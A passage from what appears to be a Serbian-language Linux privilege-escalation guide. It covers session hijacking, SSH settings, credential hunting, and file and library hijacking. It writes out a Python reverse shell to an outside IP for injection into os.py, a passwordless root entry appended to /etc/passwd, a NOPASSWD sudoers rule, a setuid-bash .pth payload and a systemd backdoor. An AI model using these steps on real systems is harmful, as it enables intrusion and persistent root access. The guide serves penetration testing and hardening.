ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Ако видите нешто попут `user:alice:rw-`, корисник може да дода sudo правило упркос рестриктивним битовима режима:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Ово је ACL пут до трајног приступа/повећања привилегија са великим утицајем, јер га је лако превидети ако се прегледа само излаз команде `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Отворене shell сесије

Приступ GNU Screen-у између корисника зависи од **конфигурације и ACL-а покренуте сесије**, а не само од верзије. [Документација GNU Screen-а наводи](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) да мора бити изграђен са подршком за више корисника; `multiuser on` и дозвола `acladd` или одговарајућа дозвола `aclchg` омогућавају другом кориснику да се повеже. [У документацији се такође захтева setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) за проналажење сесије другог корисника. Видљив сокет у власништву root-а или SUID бинарна датотека `screen` сами по себи не доказују да је доступна root shell сесија. Пре него што то сматрате ескалацијом привилегија, проверите да ли је активна сесија подешена за више корисника, да ли тренутни корисник има ефективну дозволу за унос/извршавање команди и да ли се shell у тој сесији покреће као привилеговани власник.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>отмицање screen сесија

**Прикажи screen сесије**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![отмицање screen сесија — локације сокета (неки системи излажу један као симболичку везу ка другом): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Повежи се са сесијом**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>отмицање tmux сесија

Ово је био проблем са **старијим верзијама tmux-а**. Нисам успео да отмем tmux сесију (v2.1) коју је покренуо root, користећи налог без привилегија.

**Прикажи tmux сесије**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Локације сокета (неки системи излажу један као симболичку везу ка другом) — отмица tmux сесија: tmux -S /tmp/dev sess ls Прикажи сесије помоћу тог сокета; помоћу њега можеш да покренеш tmux сесију...](<../../images/image (837).png>)

**Повежи се са сесијом**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Погледај **HTB машину Valentine** за пример.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Предвидиви PRNG у Debian OpenSSL-у — CVE-2008-0166

Кључеви генерисани помоћу погођених Debian или изведених OpenSSL верзија током историјског периода рањивости можда имају предвидиву случајност; тренутна дистрибуција хоста или закрпљена верзија OpenSSL-а не доказују како је старији кључ генерисан. Провери **конкретни кључ** у одговарајућој историјској црној листи и провери његово порекло. Debian-ов [приручник за `ssh-vulnkey`](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) описује проверу јавних кључева и датотеке `authorized_keys`, а [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) бележи исправку за OpenSSL. Унос у датотеци `authorized_keys` привилегованог налога указује на могућност ескалације само ако је могуће повратити одговарајући приватни кључ и ако важећа SSH политика и даље прихвата тај кључ за тај налог; слаб **кључ хоста** сам по себи није акредитив за пријаву. Замени компромитоване кључеве и уклони стара овлашћења за њих.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Занимљиве вредности SSH конфигурације

- **PasswordAuthentication:** Одређује да ли је дозвољена аутентификација лозинком. Подразумевана вредност у изворном OpenSSH-у је `yes`; конфигурација дистрибуције може је изменити.
- **PubkeyAuthentication:** Одређује да ли је дозвољена аутентификација јавним кључем. Подразумевана вредност је `yes`.
- **PermitEmptyPasswords**: Када је дозвољена аутентификација лозинком, одређује да ли сервер дозвољава пријављивање на налоге са празним лозинкама. Подразумевана вредност је `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Датотеке за контролу пријављивања

Ове датотеке утичу на то ко може да се пријави и на који начин:

- **`/etc/nologin`**: ако постоји, блокира пријављивање корисника који нису root и приказује своју поруку.
- **`/etc/securetty`**: ograničava gde root može da se prijavi (lista dozvoljenih TTY-ja).
- **`/etc/motd`**: poruka prikazana nakon prijave (može otkriti detalje o okruženju ili održavanju).

### PermitRootLogin

Određuje da li root može da se prijavi putem SSH-a. Podrazumevana vrednost u upstream OpenSSH-u je `prohibit-password`; konfiguracija distribucije može je zameniti. Moguće vrednosti:

- `yes`: root može da se prijavi pomoću lozinke i privatnog ključa
- `without-password` ili `prohibit-password`: root može da se prijavi samo pomoću privatnog ključa
- `forced-commands-only`: root može da se prijavi samo pomoću privatnog ključa i ako su navedene opcije za komande
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Pouzdana sertifikaciona tela za SSH korisnike

`TrustedUserCAKeys` navodi javne ključeve kojima sshd veruje da potpisuju sertifikate **korisnika** . Ako je odgovarajući privatni CA ključ čitljiv korisniku sa manjim privilegijama, proverite ko može da dobije sertifikat i kao koji principal naloga bi mogao da se autentifikuje. `AuthorizedPrincipalsFile` ili `AuthorizedPrincipalsCommand` mogu da ograniče prihvaćena imena; ako nijedno nije konfigurisano, sertifikat mora da sadrži ime ciljnog naloga. `PermitRootLogin prohibit-password` onemogućava autentifikaciju root-a lozinkom, ali i dalje može da dozvoli autentifikaciju sertifikatom. Sama putanja do izloženog ključa ne dokazuje pristup: proverite par javnog i privatnog ključa, efektivna `Match` pravila, smernice za nalog, lozinku ključa, opoziv i prihvaćene algoritme potpisa. Ne uključujte bajtove privatnog ključa u izlaz enumeracije. Pogledajte [priručnik za konfiguraciju OpenSSH servera](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Privatni CA ključ može biti upotrebljiv i **ako nije čitljiv** trenutnom korisniku, ukoliko pravilo delegiranja privilegija dozvoljava tom korisniku da pod identitetom vlasnika ključa pokrene neograničeni [potpisivač sertifikata kao što je `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s). Uporedite tačnu dozvoljenu komandu i argumente sa pristupom naloga potpisivača ključu, javnim CA-om kojem veruje efektivna konfiguracija sshd-a, principalom prihvaćenim za ciljni nalog, važenjem sertifikata i pravilima prijave tog naloga. Delegirana komanda za potpisivanje ili sama datoteka pouzdanog CA-a ne dokazuje pristup drugom nalogu; nemojte potpisivati probni sertifikat tokom pasivne enumeracije.

O zasebnoj putanji poverenja CA-a za pojedinačne naloge pogledajte [Zabuna oko razdvajača principal-a u SSH sertifikatu](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Određuje datoteke koje sadrže javne ključeve za autentifikaciju korisnika. Može da sadrži tokene kao što je `%h`, koji će biti zamenjeni matičnim direktorijumom. **Možete navesti apsolutne putanje** (koje počinju znakom `/`) ili **relativne putanje u odnosu na matični direktorijum korisnika**. Na primer:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Ta konfiguracija znači da će, ako pokušate da se prijavite **privatnim** ključem korisnika „**testusername**“, ssh uporediti javni ključ vašeg ključa sa ključevima u `/home/testusername/.ssh/authorized_keys` i `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Prosleđivanje SSH agenta omogućava vam da **koristite svoje lokalne SSH ključeve umesto da ostavljate ključeve** (bez lozinki!) na serveru. Tako ćete moći da se **povežete** putem SSH-a **sa jednim hostom** , a zatim odatle da se **povežete sa drugim** hostom **koristeći** **ključ** koji se nalazi na vašem **početnom hostu**.

Ovu opciju treba da podesite u `$HOME/.ssh.config` ovako:

```
Host example.com
  ForwardAgent yes
```

Imajte na umu da će, ako je `Host` `*` svaki put kada korisnik pređe na drugu mašinu, taj host moći da pristupi ključevima (što predstavlja bezbednosni problem).

Datoteka `/etc/ssh_config` može da **nadjača** ovu **opciju** i dozvoli ili zabrani ovu konfiguraciju.\
Datoteka `/etc/sshd_config` može da **dozvoli** ili **zabrani** prosleđivanje ssh-agent-a pomoću ključne reči `AllowAgentForwarding` (podrazumevana vrednost je dozvoljeno).

Ako u nekom okruženju naiđete na konfigurisan Forward Agent, pročitajte sledeću stranicu jer **možda možete da ga zloupotrebite za eskalaciju privilegija**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Zanimljive datoteke

### <span class="translation-source-anchor" id="profiles-files"></span>Datoteke profila

Datoteka `/etc/profile` i datoteke u direktorijumu `/etc/profile.d/` predstavljaju **skripte koje se izvršavaju kada korisnik pokrene novu ljusku**. Zato, ako možete da **pišete u bilo koju od njih ili da je izmenite, možete da eskalirate privilegije**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Ako pronađete neku sumnjivu skriptu profila, proverite da li sadrži **osetljive podatke**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Datoteke Passwd/Shadow

U zavisnosti od operativnog sistema, datoteke `/etc/passwd` i `/etc/shadow` možda imaju drugačije nazive ili mogu postojati njihove rezervne kopije. Zato se preporučuje da ih **sve pronađete** i **proverite da li možete da ih čitate** , kako biste utvrdili **da li se u njima nalaze heševi** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Ponekad se **heševi lozinki** mogu pronaći u datoteci `/etc/passwd` (ili ekvivalentnoj datoteci).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Datoteka /etc/passwd sa dozvolom upisa

Najpre generišite lozinku pomoću jedne od sledećih komandi.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Zatim dodajte korisnika `hacker` i postavite generisanu lozinku.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Na primer: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Sada možete da upotrebite komandu `su` sa `hacker:hacker`

Umesto toga, možete upotrebiti sledeće redove da dodate probnog korisnika bez lozinke.\
UPOZORENJE: time možete da oslabite trenutnu bezbednost mašine.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

NAPOMENA: Na BSD platformama, `/etc/passwd` se nalazi u datotekama `/etc/pwd.db` i `/etc/master.passwd`, a `/etc/shadow` je preimenovana u `/etc/spwd.db`.

Proverite da li možete da **pišete u neke osetljive datoteke**. Na primer, možete li da pišete u neku **konfiguracionu datoteku servisa**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Na primer, ako mašina pokreće **tomcat** server i možete da **izmenite konfiguracionu datoteku Tomcat servisa u direktorijumu /etc/systemd/,** možete da izmenite sledeće redove:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Vaša bekdor skripta će se izvršiti sledeći put kada se tomcat pokrene.

### <span class="translation-source-anchor" id="check-folders"></span>Proverite direktorijume

Sledeći direktorijumi mogu sadržati rezervne kopije ili zanimljive informacije: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Verovatno nećete moći da pročitate poslednji, ali pokušajte)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Neobične lokacije/datoteke u vašem vlasništvu

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Izmenjene datoteke u poslednjih min

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Sqlite DB datoteke

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

U čitljivim bazama podataka aplikacija pregledajte nazive tabela i kolona u potrazi za korisničkim imenima i heševima lozinki. Pronalaženje heša, oporavak lozinke iz njega i dokazivanje da se ona koristi i za lokalni nalog zasebni su koraci; generički heksadecimalni niz od 32 znaka nije dovoljan da bi se zaključilo da je reč o MD5 hešu ili da je moguć pristup nalogu.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml datoteke

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Ako čitljiva istorija ljuske sadrži komandu `sudo` iza koje sledi kratak red nalik lozinci, ručno pregledajte okolne redove. Lozinka uneta u uobičajeni odzivnik za `sudo` ne čuva se u istoriji ljuske; naredni red je samo mogući slučajni unos u ljusku, a ne dokaz da je lozinka ispravna. Oznaka `.sudo_as_admin_successful` beleži prethodnu upotrebu, a ne trenutno ovlašćenje.

### <span class="translation-source-anchor" id="hidden-files"></span>Skrivene datoteke

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Skripte/binarne datoteke u PATH-u**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Veb-datoteke**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Rezervne kopije**

Pregledajte čitljive datoteke u direktorijumima rezervnih kopija, kao i datoteke čiji **nazivi** sadrže `backup`: arhiva sa nejasnim nazivom ili šifrovanom ekstenzijom i dalje može otkriti stare podatke aplikacije. Šifrovana arhiva samo je mogući izvor izloženih podataka. Oporavak lozinke, pregled njenog sadržaja, izdvajanje heša aplikacije i provera da li se ta lozinka koristi i za Unix nalog zasebni su koraci koje treba proveriti; heš u arhivi ne dokazuje da je moguć lokalni prijavljivanje.

Čitljive rezervne kopije virtuelnih mašina zaslužuju isti pregled. Konfiguracija VirtualBox-a `.vbox` može da identifikuje prikačene slike `.vdi` i da sadrži metapodatke o ključu šifrovanog diska; [VirtualBox dokumentuje da se šifrovani ključ podataka čuva u konfiguraciji virtuelne mašine](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). I konfiguracija i slika moraju biti dostupne da bi bio moguć pregled diska van mreže. Tom virtuelnom disku može biti potreban zaseban [LUKS sloj šifrovanja](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), što zahteva poseban ključ. Čak i nakon ovlašćenog dešifrovanja, stare skripte ili konfiguracija mogu sadržati lozinku; utvrdite da li je akreditiv i dalje važeći za nalog na hostu i da li njegova efektivna `sudo` politika dozvoljava privilegovanu komandu pre nego što ovo proglasite lokalnom eskalacijom privilegija. Popišite putanje i dozvole bez kopiranja, dešifrovanja ili montiranja slika tokom pasivnog pregleda.

Pri pregledu čitljive arhive najpre izlistajte nazive članova, pa tek onda bilo šta raspakujte: u njoj mogu biti skrivene datoteke za autentifikaciju, materijal sa kodovima za oporavak ili SSH ključevi, čak i ako su aktivne kopije zaštićene. Nazivi datoteka samo ukazuju na mogući trag; zasebno proverite materijal i da li se podaci koriste i za druge naloge.

Dajte prednost **čitljivim arhivama u vlasništvu drugog korisnika** u direktorijumima rezervnih kopija, posebno arhivama čiji je vlasnik root i onima kojima se može pristupiti preko članstva u grupi. Stara arhiva može sadržati konfiguraciju ili tajnu za autentifikaciju čak i kada je aktivna kopija zaštićena. Za lokalni interfejs za upravljanje rezervnim kopijama, kao što je [Backrest](https://garethgeorge.github.io/backrest/), proverite efektivni nalog usluge i da li korisnik sa nižim privilegijama može da čita njenu konfiguraciju ili da se autentifikuje u interfejsu. Njegove [kuke](https://garethgeorge.github.io/backrest/docs/hooks) i [interfejs za komande restic-a](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) mogu da rade sa dozvolama demona za datoteke i komande; samo činjenica da osluškuje na loopback interfejsu ne određuje posledice. `passwordBcrypt` у Backrest-у је bcrypt хеш кодиран у base64 формату у његовом [коду за аутентификацију](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), а не лозинка у отвореном тексту. Потврдите идентитет сервиса, важеће акредитиве и приступ релевантном плану или репозиторијуму пре него што изложену архиву или кориснички интерфејс сматрате границом привилегија.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Познате датотеке које садрже лозинке

Прочитајте код алатке [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); она претражује **више могућих датотека које би могле да садрже лозинке**.\
**Још једна занимљива алатка** коју можете користити за то је: [**LaZagne**](https://github.com/AlessandroZ/LaZagne), апликација отвореног кода која служи за преузимање бројних лозинки сачуваних на локалном рачунару за Windows, Linux и Mac.

Ако је датотека `/etc/guacamole/guacamole.properties` читљива, проверите подешавања везе са базом података `mysql-*`, `postgresql-*` или `sqlserver-*`. Ако је налогу одобрено читање Guacamole JDBC табела, `guacamole_connection_parameter` може да садржи сачуване вредности за SSH `username`, `password`, `private-key` или `passphrase`. Почните од ИД-ова веза и назива параметара, а затим прегледајте само релевантне редове; сачувана вредност може бити динамички токен или референца на трезор, а не поново употребљива тајна. Погледајте [Guacamole JDBC шему](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) и [параметре SSH везе](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

[Менаџер лозинки pswm](https://github.com/Julynx/pswm#usage) подразумевано чува шифровани трезор у `~/.local/share/pswm/pswm`. Ако је трезор другог корисника видљив, проверите коме припада и да ли ваш налог заиста може да га чита. Сама путања до трезора не открива акредитиве; проналажење главне лозинке, откривање поново употребљиве лозинке налога и потврда привилегија тог налога одвојени су кораци.

[Подразумевана база података алатке Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) је `~/.passpie/`, са привеском кључева `.keys` и шифрованим датотекама акредитива `.pass` у директоријумима група. Видљиви директоријум базе података само указује на путању: потврдите приступ кључу и релевантном шифрованом запису, евентуалну потребну главну приступну фразу и да ли опорављени акредитив припада налогу са већим привилегијама. Passpie подржава и [прилагођене путање до базе података](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), тако да подразумевана путања не обухвата све могућности. Аутоматизовано пописивање треба да наведе метаподатке, а да не извози акредитиве нити исписује материјал кључева.

### <span class="translation-source-anchor" id="logs"></span>Евиденције

Ако можете да читате евиденције, можда ћете у њима пронаћи **занимљиве/поверљиве информације**. Што је евиденција чуднија, то ће вероватно бити занимљивија.\
Такође, нека „**лоше**“ подешене (са задњим вратима?) **евиденције ревизије** могу да вам омогуће да **бележите лозинке** у евиденцијама ревизије, као што је објашњено у овом чланку: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

За **читање евиденција, група** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) биће веома корисна.

### <span class="translation-source-anchor" id="shell-files"></span>Датотеке шкољке

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Претрага генеричких акредитива/регуларних израза

Требало би и да потражите датотеке које садрже реч „**лозинка**“ у свом **називу** или у **садржају**, као и да потражите IP адресе и имејл адресе у евиденцијама или обрасце хешева.\
Ovde neću navoditi kako se sve ovo radi, ali ako vas zanima, možete proveriti poslednje provere koje obavlja [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Datoteke sa dozvolom za upis

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Otimanje Python biblioteke

Ako znate **gde** će se izvršavati Python skripta i **možete da upisujete** u tu fasciklu ili možete da **menjate Python biblioteke**, možete da izmenite OS biblioteku i umetnete u nju zadnja vrata (ako možete da upisujete u fasciklu u kojoj će se izvršavati Python skripta, kopirajte i nalepite biblioteku os.py).

Da biste **umetnuli zadnja vrata u biblioteku** , samo dodajte sledeći red na kraj biblioteke os.py (promenite IP i PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Upisiva `.pth` datoteka koju obrađuje `site.addsitedir()`

Nemojte tretirati `site.addsitedir(DIR)` kao ekvivalent za `sys.path.append(DIR)`. Ona obrađuje i svaku datoteku `*.pth` u direktorijumu `DIR`. Red koji počinje sa `import`, iza kog sledi razmak ili tabulator, izvršava se kao Python kôd. Redovi sa putanjama se, umesto toga, razrešavaju u odnosu na direktorijum site i dodaju samo ako postoje.<sup>[[38]](#references)</sup>

Ovo dovodi do eskalacije privilegija kada program Python koji se može pokrenuti pomoću sudo-a ili ima druge privilegije pozove `site.addsitedir()` nad direktorijumom u koji trenutni korisnik ili neka od njegovih grupa mogu da upisuju. Kôd iz datoteke `.pth` izvršava se dok privilegovani program podešava putanju za uvoz, pre nego što se pokrene njegova uobičajena radnja.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Izvršivi sadržaj datoteke `.pth` mora da stane u jedan red, ali tačka-zarez omogućava više naredbi. Na primer, putanja izvršavanja sa root privilegijama može da napravi Bash kopiju sa setuid bitom; pokrenite Bash sa opcijom `-p` kako bi zadržao svoj efektivni ID.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Opcija `-S` samo isključuje automatsku Python inicijalizaciju modula `site`. Ona ne štiti program koji izričito uvozi `site` i poziva `site.addsitedir()`. Uklonite direktorijume u koje napadač može da upisuje iz privilegovanih putanja za uvoz i zahtevajte da direktorijum i njegove datoteke `.pth` budu u vlasništvu privilegovanog administratora i da samo on može da ih menja.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Eksploatacija logrotate-a

Privilegovan posao `logrotate` može da omogući upisivanje datoteka između korisnika kada zaista rotira log datoteku unutar direktorijuma koji korisnik sa nižim privilegijama može da zameni ili preusmeri tokom rotacije. Sama činjenica da je log datoteka upisiva samo je povod za dalju proveru. Potvrdite tačno aktivno pravilo i njegove direktive `create`, `olddir` i `su`; efektivni identitet planera; dozvole za upisivanje i pretraživanje nadređenog direktorijuma log datoteke; i da li instalirana verzija i smernice dozvoljavaju promenu odredišta. Da bi upisivanje u datoteku za pokretanje dovelo do izvršavanja komandi, kasnija privilegovana ljuska takođe mora da učita nastalu datoteku. Pregledajte raspored, pravilo, verziju/pakovanje i metapodatke putanje, bez pokretanja rotacije ili pokušaja trke.

> [!TIP]
> Nemojte smatrati `3.18.0` ili bilo koji niz verzije sam po sebi granicom za mogućnost eksploatacije. [Dnevnik izmena upstream projekta](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) beleži ojačavanje zaštite direktorijuma i simboličkih veza u više izdanja, a distribucije mogu da prenesu ispravke u starije verzije. [Upstream priručnik](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) preporučuje `su` kada root rotira logove u direktorijumima kojima upravljaju korisnici bez privilegija; proverite efektivno pravilo i stvarno ponašanje.

Detaljnije informacije o ranjivosti možete pronaći na ovoj stranici: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Ovu ranjivost možete da iskoristite pomoću alata [**logrotten**](https://github.com/whotwagner/logrotten).

Ova ranjivost je veoma slična ranjivosti [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx evidencije),** pa kad god otkrijete da možete da menjate evidencije, proverite ko upravlja njima i da li možete da eskalirate privilegije tako što ćete zameniti evidencije simboličkim vezama.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Referenca ranjivosti:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Datoteka `ifcfg-*` predstavlja trag za proveru kada korisnik sa nižim privilegijama može da je kreira ili menja **i** kada će putanja za aktiviranje mreže sa višim privilegijama pročitati baš tu datoteku. Proverite efektivne dozvole za datoteku i direktorijum, izabrani interfejs, instaliranu implementaciju komandi `ifup`/`ifdown` i ko ih poziva. Sama mogućnost pisanja u datoteku ne dovodi do izvršavanja. [Vodič za umrežavanje u RHEL-u 7 kompanije Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) pravi razliku između nasleđenih mrežnih skripti i NetworkManager-a: ovaj drugi sam po sebi ne pokreće prve. [Dokumentacija za RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) navodi da njegov podrazumevani `ifup`/`ifdown` koristi NetworkManager, dok opcioni paket za nasleđenu podršku sadrži skripte ljuske.

Na sistemu koji zaista koristi nasleđene skripte sa privilegijama, dodela vrednosti u `ifcfg-*` datoteci koja se učitava u ljusku bez navodnika, poput `NAME=`, može preći granicu izvršavanja koda. Proverite tačan parser, vrednost i putanju aktivacije; nemojte zaključivati da se sadržaj tumači kao komanda ljuske samo na osnovu imena datoteke ili prisustva NetworkManager-a. Omotač dozvoljen kroz sudo koji upisuje korisnički unos u datoteku `ifcfg-*`, a zatim poziva nasleđeni `ifup`, predstavlja zaseban način da se pređe ova granica, čak i kada korisnik ne može direktno da menja datoteku.

Na primer: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
